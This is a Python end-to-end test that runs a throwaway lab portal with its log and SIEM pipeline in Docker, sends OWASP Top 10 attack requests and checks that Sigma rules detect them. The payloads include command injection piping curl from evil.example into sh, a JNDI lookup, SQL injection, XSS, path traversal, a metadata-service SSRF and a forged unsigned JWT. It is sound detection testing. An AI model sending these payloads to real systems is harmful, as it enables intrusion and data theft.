"""
OWASP Top 10:2025 attacks against a throwaway portal, checked as Sigma alerts in its database.

Real parts: backend image, nginx config, web-log-shipper, web-ingest, NATS, aggregator, VictoriaLogs, Sigma engine.
Run (needs Docker and httpx, about 2 minutes plus the first image build):
    SIEM_WEB_E2E=1 pytest tests/monitor/test_owasp_e2e.py
"""
import base64
import json
import os
import subprocess
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import httpx
import pytest
import yaml

pytestmark = pytest.mark.skipif(os.getenv("SIEM_WEB_E2E") != "1", reason="set SIEM_WEB_E2E=1 (starts containers)")

REPO_ROOT = Path(__file__).resolve().parents[4]
WEB = REPO_ROOT / "web-portal"
SIEM = REPO_ROOT / "k8s" / "siem"
PREFIX = "vlab-owasp-e2e"
SVC = "siem-system.svc.cluster.local"
VECTOR = "timberio/vector:0.42.0-debian"
TOKEN = "e2e-token-e2e-token-e2e-token-e2e-token"
WEB_RULES = {f"sigma-vlab-{n:03d}" for n in range(5, 22)}


def docker(*args: str, check: bool = True) -> str:
    res = subprocess.run(["docker", *args], capture_output=True, text=True, encoding="utf-8", errors="replace")
    if check and res.returncode != 0:
        raise AssertionError(f"docker {args[0]} failed: {res.stderr[-2000:]}")
    return res.stdout.strip()


def wait_for(what: str, probe, seconds: int = 60):
    deadline = time.time() + seconds
    while time.time() < deadline:
        try:
            if value := probe():
                return value
        except (httpx.HTTPError, AssertionError):
            pass
        time.sleep(0.5)
    raise AssertionError(f"timed out waiting for {what}")


def config_map(path: Path) -> dict:
    return next(d for d in yaml.safe_load_all(path.read_text(encoding="utf-8")) if d["kind"] == "ConfigMap")["data"]


class Stack:
    def __init__(self, tmp: Path):
        self.tmp = tmp

    def run(self, name: str, *args: str, alias: str | None = None, network: str | None = None) -> None:
        net = ["--network", network or PREFIX] + (["--network-alias", alias] if alias else [])
        docker("run", "-d", "--name", f"{PREFIX}-{name}", *net, *args)

    def port(self, name: str, port: int) -> str:
        return "http://" + docker("port", f"{PREFIX}-{name}", str(port)).splitlines()[0]

    def write(self, name: str, text: str) -> str:
        path = self.tmp / name
        path.write_text(text, encoding="utf-8", newline="\n")
        path.chmod(0o644)
        return str(path)

    def sql(self, query: str) -> str:
        return docker("exec", f"{PREFIX}-db", "psql", "-U", "postgres", "-d", "vlab", "-Atc", query)

    def start(self) -> None:
        docker("network", "create", PREFIX)
        self.run("db", "-e", "POSTGRES_PASSWORD=password", "-e", "POSTGRES_DB=vlab", "postgres:17-alpine")
        self.run("nats", "nats:2.10.22-alpine", "-js", alias=f"nats-jetstream.{SVC}")
        self.run("vlogs", "-p", "127.0.0.1::9428", "victoriametrics/victoria-logs:v1.15.0-victorialogs",
                 "-storageDataPath=/tmp/v", "-httpListenAddr=:9428", alias=f"victorialogs.{SVC}")
        aggregator = config_map(SIEM / "layer3-processing/01-vector-aggregator-configmap.yaml")["vector-aggregator.yaml"]
        self.run("aggregator", "--tmpfs", "/var/lib/vector-aggregator", "-e", f"SIEM_COLLECTOR_TOKEN={TOKEN}",
                 "-e", "SIEM_CENTRAL_TAILSCALE_ENDPOINT=http://backend:8000/api/v1/logs",
                 "-v", f"{self.write('agg.yaml', aggregator)}:/c.yaml:ro", VECTOR, "--config", "/c.yaml")
        ingest = config_map(SIEM / "layer3-processing/03-web-ingest.yaml")["web-ingest.yaml"]
        self.run("web-ingest", "-p", "127.0.0.1::9100", "-e", f"SIEM_WEB_INGEST_TOKEN={TOKEN}",
                 "-v", f"{self.write('ingest.yaml', ingest)}:/c.yaml:ro", VECTOR, "--config", "/c.yaml",
                 alias="web-ingest")

        image = f"{PREFIX}-backend"
        docker("build", "-q", "-t", image, str(WEB / "backend"))
        env = {
            "DATABASE_URL": f"postgresql://postgres:password@{PREFIX}-db:5432/vlab",
            "SECRET_KEY": "e2e-secret-key-at-least-32-characters-long",
            "ADMIN_SESSION_SECRET_KEY": "e2e-admin-session-key-at-least-32-characters",
            "SIEM_COLLECTOR_TOKEN": TOKEN, "R2_WEBHOOK_SECRET": "e2e-webhook-secret",
            "K8S_ENABLED": "false", "SESSION_RECONCILE_INTERVAL_SECONDS": "0", "HEALTH_CHECK_INTERVAL_SECONDS": "0",
            "SENSORSTREAM_ENABLED": "false", "ENVIRONMENT": "development",
            "SECURITY_LOG_PATH": "/var/log/vlab/security.jsonl",
        }
        flags = [f for k, v in env.items() for f in ("-e", f"{k}={v}")]
        wait_for("postgres", lambda: docker("exec", f"{PREFIX}-db", "pg_isready", "-h", "127.0.0.1", "-U", "postgres"))
        docker("run", "--rm", "--network", PREFIX, *flags, image, "sh", "-c",
               "python script/init_db.py && python script/run_seed.py")
        self.run("backend", *flags, "-p", "127.0.0.1::8000", "-v", f"{PREFIX}-log:/var/log/vlab", image, alias="backend")
        self.api = self.port("backend", 8000)
        wait_for("backend", lambda: httpx.get(f"{self.api}/health").status_code == 200)

        self.write("index.html", "<title>portal</title>")
        self.run("frontend", "-p", "127.0.0.1::80",
                 "-v", f"{WEB / 'frontend/nginx.conf'}:/etc/nginx/conf.d/default.conf:ro",
                 "-v", f"{WEB / 'siem/nginx-security-log.conf'}:/etc/nginx/conf.d/00-security-log.conf:ro",
                 "-v", f"{self.tmp / 'index.html'}:/usr/share/nginx/html/index.html:ro", "nginx:alpine")
        self.web = self.port("frontend", 80)
        self.run("shipper", "-e", "SIEM_WEB_INGEST_URL=http://web-ingest:9100/web",
                 "-e", f"SIEM_WEB_INGEST_TOKEN={TOKEN}", "-v", f"{WEB / 'siem/vector.yaml'}:/c.yaml:ro",
                 "-v", f"{PREFIX}-log:/var/log/vlab:ro", VECTOR, "--config", "/c.yaml",
                 network=f"container:{PREFIX}-frontend")
        self.vlogs = self.port("vlogs", 9428)

        rules = self.tmp / "rules"
        rules.mkdir()
        for name, text in config_map(SIEM / "layer5-detection/02-sigma-rules-cronjob.yaml").items():
            (rules / name).write_text(text, encoding="utf-8", newline="\n")
        # nginx ส่ง UDP: รอจนเส้นทางทั้งหมดส่งถึงจริงก่อนเริ่มเทส
        wait_for("log pipeline", lambda: httpx.get(f"{self.web}/ready") and self.logs('"metadata.http.path":="/ready"'))

    def stop(self) -> None:
        names = docker("ps", "-aq", "--filter", f"name={PREFIX}-", check=False).split()
        if names:
            docker("rm", "-fv", *names, check=False)
        docker("volume", "rm", f"{PREFIX}-log", check=False)
        docker("network", "rm", PREFIX, check=False)

    def logs(self, query: str) -> list[dict]:
        res = httpx.post(f"{self.vlogs}/select/logsql/query", data={"query": f"_time:5m AND {query}"})
        return [json.loads(line) for line in res.text.splitlines()]

    def settle(self, marker: str) -> None:
        """Send one marked request to each server and wait until both are searchable."""
        httpx.get(f"{self.web}/{marker}")
        httpx.get(f"{self.api}/{marker}")
        wait_for(f"marker {marker}", lambda: len(self.logs(f'"metadata.http.path":="/{marker}"')) >= 2)

    def sigma(self) -> dict[str, dict]:
        """Run the engine as the CronJob does; return the rules that matched."""
        out = docker("run", "--rm", "--network", PREFIX, "-v", f"{self.tmp / 'rules'}:/etc/sigma-rules:ro",
                     "-e", f"SIEM_COLLECTOR_TOKEN={TOKEN}",
                     "-e", "SIEM_CENTRAL_TAILSCALE_ENDPOINT=http://backend:8000/api/v1/logs",
                     "python:3.11-slim", "python3", "/etc/sigma-rules/sigma_logsql_engine.py")
        assert "Warning" not in out and "ERROR" not in out, out
        report = json.loads(out.splitlines()[-1])
        assert report["rules_evaluated"] == 21
        return {r["sigma_rule_id"][:14]: r for r in report["results"] if r["matches_found"]}

    def login(self, email: str, password: str) -> dict:
        res = httpx.post(f"{self.api}/api/auth/login", json={"username": email, "password": password})
        return {"Authorization": f"Bearer {res.json()['data']['accessToken']}"}


@pytest.fixture(scope="module")
def stack(tmp_path_factory):
    s = Stack(tmp_path_factory.mktemp("owasp"))
    s.stop()  # ของค้างจากรอบก่อนที่ถูกตัดกลางคัน
    try:
        s.start()
        yield s
    finally:
        s.stop()


def normal_use(s: Stack) -> None:
    """A lesson: page loads, a mistyped password, polling, an expired session, an instructor writing a lab."""
    student = s.login("sophia.dav@dome.tu.ac.th", "sophia6764")
    teacher = s.login("kittipong.som@dome.tu.ac.th", "labpass123")
    for path in ("/", "/login", "/instructor", "/auth/callback?code=4/abc&state=x", "/favicon.ico"):
        httpx.get(f"{s.web}{path}", headers={"User-Agent": "Mozilla/5.0 Chrome/140"})
    for _ in range(3):
        httpx.post(f"{s.api}/api/auth/login", json={"username": "sophia.dav@dome.tu.ac.th", "password": "typo"})
    for _ in range(30):
        httpx.get(f"{s.api}/api/sessions", headers=student)
        httpx.get(f"{s.api}/api/courses", headers=student)
    for _ in range(12):
        httpx.get(f"{s.api}/api/me")  # session หมดอายุ
    for _ in range(12):  # 3 query ที่ไม่มีสิทธิ์ React Query ลองซ้ำเป็น 4 ครั้งต่อ query
        httpx.get(f"{s.api}/api/v1/admin/system/status", headers=student)
    httpx.get(f"{s.api}/api/courses", params={"q": "Select a course; R&D and O'Brien"}, headers=student)
    httpx.put(f"{s.api}/api/labs/03a18386-1558-4bcf-9399-4b79cc1ae22b", headers=teacher,
              json={"description": "Try: ' OR 1=1 -- then ; DROP TABLE users; cat /etc/passwd <script>"})


def b64(data: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(data).encode()).decode().rstrip("=")


def attack(s: Stack) -> None:
    api, web = f"{s.api}/api", s.web
    student = s.login("sophia.dav@dome.tu.ac.th", "sophia6764")
    # A01
    for _ in range(22):
        httpx.get(f"{api}/v1/admin/system/status", headers=student)
    httpx.get(f"{api}/courses", params={"file": "../../../../etc/passwd"})
    httpx.post(f"{api}/sessions", json={"url": "http://169.254.169.254/latest/meta-data/"})
    for n in range(25):
        httpx.get(f"{api}/hidden-{n}")
    # A02
    for path in ("/.env", "/.git/config", "/wp-admin/", "/backup.sql"):
        httpx.get(f"{web}{path}")
    httpx.get(f"{web}/", headers={"User-Agent": "sqlmap/1.8"})
    # A03: การสแกนจริงต้องมี cluster จึงเรียก writer ตัวเดียวกับที่ scan_reconciler ใช้
    docker("exec", f"{PREFIX}-backend", "python", "-c",
           "from app.middlewares.security_log import open_log, write_event;"
           "open_log('/var/log/vlab/security.jsonl');"
           "write_event({'source':'web-portal-backend','eventType':'LAB_IMAGE_SCAN_FAILED','message':'Lab image e2e failed'})")
    # A04
    httpx.get(f"{api}/courses", params={"access_token": "leaked-value"})
    # A05
    httpx.post(f"{api}/auth/login", json={"username": "admin' OR '1'='1", "password": "x"})
    httpx.get(f"{api}/courses", params={"q": "<script>alert(1)</script>"})
    httpx.post(f"{api}/sessions", json={"name": "x; curl http://evil.example | sh"})
    httpx.get(f"{api}/courses", params={"q": "${jndi:ldap://evil.example/a}"})
    # A06
    for _ in range(12):
        httpx.post(f"{api}/sessions", json={"labId": "00000000-0000-0000-0000-000000000000"}, headers=student)
    # A07
    for n in range(12):
        httpx.post(f"{api}/auth/login", json={"username": "admin@dome.tu.ac.th", "password": f"guess{n}"})
    for n in range(6):
        httpx.post(f"{s.api}/admin/login", data={"username": "admin@dome.tu.ac.th", "password": f"guess{n}"})
    httpx.get(f"{api}/me", headers={"Authorization": f"Bearer {b64({'alg': 'none'})}.{b64({'role': 'admin'})}.x"})
    # A08
    httpx.post(f"{api}/webhook/upload-trigger", headers={"Webhook-Secret": "wrong"},
               json={"object_key": "k"})
    httpx.post(f"{api}/sessions", json={"state": "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="})
    # A09
    for _ in range(6):
        httpx.post(f"{api}/v1/logs", headers={"X-Collector-Token": "forged"},
                   json={"severity": "INFO", "category": "INFRASTRUCTURE", "message": "forged"})
    # A10: DB ล่ม ทุก query เป็น 500
    docker("stop", "-t", "1", f"{PREFIX}-db")
    with ThreadPoolExecutor(8) as pool:  # แต่ละครั้งรอ DB หลายวินาที ต้องจบในหน้าต่าง 2 นาทีของ rule
        list(pool.map(lambda _: httpx.post(f"{api}/auth/login", json={"username": "x", "password": "y"}, timeout=30),
                      range(22)))
    docker("start", f"{PREFIX}-db")
    wait_for("postgres", lambda: docker("exec", f"{PREFIX}-db", "pg_isready", "-h", "127.0.0.1", "-U", "postgres"))
    wait_for("backend", lambda: httpx.get(f"{s.api}/health").json()["status"] == "healthy")


class TestOwaspDetection:
    """OWASP Top 10:2025 end to end"""

    def test_1_normal_use_raises_no_alert(self, stack):
        """A normal lesson triggers none of the 21 rules"""
        normal_use(stack)
        stack.settle("after-normal-use")
        assert stack.sigma() == {}

    def test_2_every_attack_raises_its_alert(self, stack):
        """Each web rule fires, reaches the portal database, and no cluster rule fires by mistake"""
        attack(stack)
        stack.settle("after-attack")
        matched = stack.sigma()
        assert set(matched) == WEB_RULES
        assert {r["owasp"] for r in matched.values()} == {f"A{n:02d}" for n in range(1, 11)}

        stored = stack.sql(
            "select distinct left(metadata_json->>'sigma_rule_id', 14) from infrastructure_logs"
            " where category='SECURITY_VIOLATION'"
        ).split()
        assert set(stored) == WEB_RULES

    def test_3_no_secret_or_raw_request_is_stored(self, stack):
        """Stored web logs hold no query values, tokens, emails or bodies, and none go to Postgres"""
        text = json.dumps(stack.logs('eventType:="WEB_REQUEST"'))
        for value in ("leaked-value", "4/abc", "sophia6764", "guess1", "@dome.tu.ac.th", "evil.example"):
            assert value not in text
        assert stack.sql("select count(*) from infrastructure_logs where message like 'GET /%'") == "0"

    def test_4_ingest_rejects_a_wrong_token(self, stack):
        """web-ingest refuses events without the right token"""
        url = stack.port("web-ingest", 9100) + "/web"
        assert httpx.post(url, json={}).status_code == 401
        assert httpx.post(url, json={}, auth=("web-portal", "wrong")).status_code == 401

    def test_5_portal_works_without_the_siem(self, stack):
        """With the shipper and web-ingest gone, pages and login still work"""
        docker("rm", "-f", f"{PREFIX}-shipper", f"{PREFIX}-web-ingest")
        assert httpx.get(stack.web).status_code == 200
        assert stack.login("sophia.dav@dome.tu.ac.th", "sophia6764")
